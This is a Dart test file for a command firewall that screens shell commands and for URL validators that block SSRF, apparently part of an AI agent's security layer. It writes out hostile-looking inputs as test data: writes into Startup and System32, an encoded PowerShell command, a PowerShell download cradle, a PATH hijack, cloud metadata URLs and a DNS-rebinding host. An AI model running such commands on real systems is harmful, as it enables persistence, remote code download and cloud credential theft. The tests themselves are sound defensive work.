import 'dart:io';

import 'package:ainet_core/security.dart';
import 'package:test/test.dart';

void main() {
  group('CommandAstFirewall', () {
    setUp(CommandAstFirewall.clearCache);

    test('Windows cmd.exe single-quote literal bypass is blocked', () {
      for (final String payload in <String>[
        r"echo pwn '>' C:\Windows\System32\evil.txt",
        r"echo 'pwn' > C:\Windows\System32\evil.txt",
        r"echo hello '>' C:\Users\Test\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.bat",
      ]) {
        final FirewallInspectionResult res =
            CommandAstFirewall.inspectAndSanitize(payload, isWindows: true);
        expect(res.isAllowed, isFalse, reason: 'Should block: $payload');
        expect(res.riskLevel, CommandRiskLevel.blocked);
      }

      final FirewallInspectionResult nonSens =
          CommandAstFirewall.inspectAndSanitize(
        "echo '>' out.txt",
        isWindows: true,
      );
      expect(nonSens.isAllowed, isTrue);
      expect(nonSens.riskLevel, CommandRiskLevel.requiresBiometric);
    });

    test('CRITICAL_COMMANDS expansion requires biometric without false positives', () {
      for (final String cmd in const <String>[
        'copy /y a.txt b.txt',
        'xcopy a b /E',
        'robocopy src dst',
        'move a.txt b.txt',
        'ren a.txt b.txt',
        'mklink /H link.txt target.txt',
        r'setx PATH C:\evil',
        'attrib +h secret.txt',
        'assoc .txt=evil',
        'ftype txtfile=evil',
        'start calc.exe',
        r'explorer C:\',
        'certreq -submit req.inf',
        'expand cab.cab out',
        r'subst Z: C:\temp',
      ]) {
        final FirewallInspectionResult res =
            CommandAstFirewall.inspectAndSanitize(cmd, isWindows: true);
        expect(res.isAllowed, isTrue, reason: cmd);
        expect(res.riskLevel, CommandRiskLevel.requiresBiometric, reason: cmd);
      }

      final FirewallInspectionResult gitOk =
          CommandAstFirewall.inspectAndSanitize(
        'git log --format=oneline',
        isWindows: true,
      );
      expect(gitOk.isSafe, isTrue);
    });

    test('obfuscation stripping, LOLBin cradles, and LRU cache work cleanly', () {
      expect(
        CommandAstFirewall.stripObfuscation('w^i^n^g^e^t list'),
        'winget list',
      );
      expect(
        CommandAstFirewall.inspectAndSanitize(
          'powershell -EncodedCommand ZQBjAGgAbwAgADEA',
        ).isBlocked,
        isTrue,
      );
      expect(
        CommandAstFirewall.inspectAndSanitize(
          'powershell -c "[System.Net.WebClient]::new().DownloadString(\'https://x\')"',
        ).requiresBiometric,
        isTrue,
      );
      expect(
        CommandAstFirewall.inspectAndSanitize('python --version').isSafe,
        isTrue,
      );

      // LRU cache returns identical result on repeat
      final FirewallInspectionResult first =
          CommandAstFirewall.inspectAndSanitize('ipconfig /all');
      final FirewallInspectionResult second =
          CommandAstFirewall.inspectAndSanitize('ipconfig /all');
      expect(first.riskLevel, CommandRiskLevel.safe);
      expect(second.normalizedCommand, first.normalizedCommand);
    });
  });

  group('SSRF & LAN Network Validators', () {
    test('validateExternalHttpUrl blocks cloud IMDS, private IPs, and DNS rebinding', () async {
      expect(
        (await validateExternalHttpUrl('http://169.254.169.254/latest/meta-data')).valid,
        isFalse,
      );
      expect(
        (await validateExternalHttpUrl('https://metadata.google.internal/v1')).valid,
        isFalse,
      );
      expect(
        (await validateExternalHttpUrl('https://10.0.0.5/api')).valid,
        isFalse,
      );
      expect(
        (await validateExternalHttpUrl('https://user:pass@api.openai.com')).valid,
        isFalse,
      );
      expect(
        (await validateExternalHttpUrl('http://api.openai.com', requireHttps: true)).valid,
        isFalse,
      );

      // Loopback allowed only when allowLoopback=true
      expect(
        (await validateExternalHttpUrl('http://127.0.0.1:11434', allowLoopback: true)).valid,
        isTrue,
      );
      expect(
        (await validateExternalHttpUrl('http://127.0.0.1:11434', allowLoopback: false)).valid,
        isFalse,
      );

      // DNS rebinding to private IP blocked
      final UrlValidationResult dnsRebind = await validateExternalHttpUrl(
        'https://rebind.attacker.example/v1',
        requireHttps: true,
        dnsLookup: (_) async => <InternetAddress>[InternetAddress('192.168.1.10')],
      );
      expect(dnsRebind.valid, isFalse);

      // Public DNS resolution allowed
      final UrlValidationResult pubDns = await validateExternalHttpUrl(
        'https://api.openai.com/v1/chat/completions',
        requireHttps: true,
        dnsLookup: (_) async => <InternetAddress>[InternetAddress('104.18.7.192')],
      );
      expect(pubDns.valid, isTrue);
    });

    test('validateLanAgentHost permits only loopback and RFC 1918 / IPv6 ULA', () {
      expect(validateLanAgentHost('127.0.0.1').ok, isTrue);
      expect(validateLanAgentHost('192.168.1.42').ok, isTrue);
      expect(validateLanAgentHost('10.20.30.40').ok, isTrue);
      expect(validateLanAgentHost('172.16.0.5').ok, isTrue);
      expect(validateLanAgentHost('[::1]').wsHost, '[::1]');
      expect(validateLanAgentHost('fd12:3456:789a::1').ok, isTrue);
      expect(validateLanAgentHost('::ffff:192.168.1.5').host, '192.168.1.5');

      expect(validateLanAgentHost('169.254.169.254').ok, isFalse);
      expect(validateLanAgentHost('8.8.8.8').ok, isFalse);
      expect(validateLanAgentHost('172.32.0.1').ok, isFalse);
      expect(validateLanAgentHost('::ffff:8.8.8.8').ok, isFalse);
    });
  });
}
